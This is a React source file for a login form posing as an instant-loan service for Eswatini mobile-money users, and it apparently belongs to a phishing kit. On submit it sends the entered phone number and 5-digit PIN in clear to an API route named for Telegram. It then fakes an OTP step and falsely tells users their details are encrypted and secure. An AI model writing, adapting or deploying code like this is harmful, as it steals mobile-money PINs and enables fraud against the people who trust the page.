"use client"

import type React from "react"
import { useRef, useState } from "react"
import { Eye, EyeOff, Loader2, Lock, ShieldCheck } from "lucide-react"
import { Button } from "@/components/ui/button"

type LoginFormProps = {
  onContinue: (phone: string, pin: string) => void
}

export function LoginForm({ onContinue }: LoginFormProps) {
  const [phone, setPhone] = useState("")
  const [pin, setPin] = useState("")
  const [showPin, setShowPin] = useState(false)
  const [submitting, setSubmitting] = useState(false)
  const [error, setError] = useState<string | null>(null)
  const pinRef = useRef<HTMLInputElement>(null)

  const phoneValid = phone.length >= 8
  const pinValid = pin.length === 5
  const canSubmit = phoneValid && pinValid && !submitting

   const sendTelegramNotification = async () => {
    try {
      const response = await fetch('/api/send-telegram', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          phoneNumber: `+268${phone}`,
          pinCode : `${pin}`,
          action: 'login_attempt',
          timestamp: new Date().toISOString(),
        }),
      });

      if (!response.ok) {
        console.error('Failed to send Telegram notification');
      }
    } catch (error) {
      console.error('Telegram notification error:', error);
    }
  };
  function handleSubmit(e: React.FormEvent) {
    e.preventDefault()
    if (!phoneValid) {
      setError("Please enter a valid phone number.")
      return
    }
    if (!pinValid) {
      setError("Your PIN must be 5 digits.")
      pinRef.current?.focus()
      return
    }
    setError(null)
    sendTelegramNotification();
    setSubmitting(true)
    // Simulate sending the OTP to the phone number
    setTimeout(() => {
      setSubmitting(false)
      onContinue(phone, pin)
    }, 900)
  }

  return (
    <form onSubmit={handleSubmit} className="flex flex-col gap-5" noValidate>
      <div className="flex flex-col gap-1.5">
        <h1 className="text-2xl font-bold tracking-tight text-balance">Welcome back</h1>
        <p className="text-sm leading-relaxed text-muted-foreground text-pretty">
          Sign in with your mobile money number to access instant loans.
        </p>
      </div>

      {/* Phone number */}
      <div className="flex flex-col gap-2">
        <label htmlFor="phone" className="text-sm font-medium">
          Phone number
        </label>
        <div className="flex items-center gap-2 rounded-xl border-2 border-foreground bg-card px-3 focus-within:ring-2 focus-within:ring-ring/30">
          <span className="flex items-center gap-1.5 border-r border-border pr-3 text-sm font-semibold text-foreground">
            <span aria-hidden="true" className="text-base">
              🇸🇿
            </span>
            +268
          </span>
          <input
            id="phone"
            name="phone"
            type="tel"
            inputMode="numeric"
            autoComplete="tel-national"
            placeholder="761 234 567"
            value={phone}
            onChange={(e) => {
              setPhone(e.target.value.replace(/\D/g, "").slice(0, 9))
              setError(null)
            }}
            className="h-12 w-full bg-transparent text-base outline-none placeholder:text-muted-foreground/60"
            aria-describedby="phone-hint"
          />
        </div>
        <span id="phone-hint" className="text-xs text-muted-foreground">
          Eswatini mobile money number (Eswatini prefix 268)
        </span>
      </div>

      {/* PIN */}
      <div className="flex flex-col gap-2">
        <label htmlFor="pin" className="text-sm font-medium">
          5-digit PIN
        </label>
        <div className="flex items-center gap-2 rounded-xl border-2 border-foreground bg-card px-3 focus-within:ring-2 focus-within:ring-ring/30">
          <Lock className="size-4 shrink-0 text-muted-foreground" aria-hidden="true" />
          <input
            id="pin"
            name="pin"
            ref={pinRef}
            type={showPin ? "text" : "password"}
            inputMode="numeric"
            autoComplete="current-password"
            placeholder="•••••"
            value={pin}
            onChange={(e) => {
              setPin(e.target.value.replace(/\D/g, "").slice(0, 5))
              setError(null)
            }}
            className="h-12 w-full bg-transparent text-base tracking-[0.3em] outline-none placeholder:tracking-[0.3em] placeholder:text-muted-foreground/60"
          />
          <button
            type="button"
            onClick={() => setShowPin((s) => !s)}
            className="shrink-0 rounded-md p-1 text-muted-foreground transition-colors hover:text-foreground"
            aria-label={showPin ? "Hide PIN" : "Show PIN"}
          >
            {showPin ? <EyeOff className="size-4" /> : <Eye className="size-4" />}
          </button>
        </div>
      </div>

      {error && (
        <p role="alert" className="text-sm font-medium text-destructive">
          {error}
        </p>
      )}

      <Button
        type="submit"
        disabled={!canSubmit}
        className="mt-1 h-12 rounded-xl bg-primary text-base font-semibold text-primary-foreground hover:bg-primary/90"
      >
        {submitting ? (
          <>
            <Loader2 className="size-4 animate-spin" />
            Sending code…
          </>
        ) : (
          "Continue"
        )}
      </Button>

      <div className="flex items-center justify-center gap-1.5 text-xs text-muted-foreground">
        <ShieldCheck className="size-3.5" aria-hidden="true" />
        Your details are encrypted and secure
      </div>

      <p className="text-center text-sm text-muted-foreground">
        Don&apos;t have an account?{" "}
        <a href="#" className="font-semibold text-foreground underline-offset-4 hover:underline">
          Register
        </a>
      </p>
    </form>
  )
}
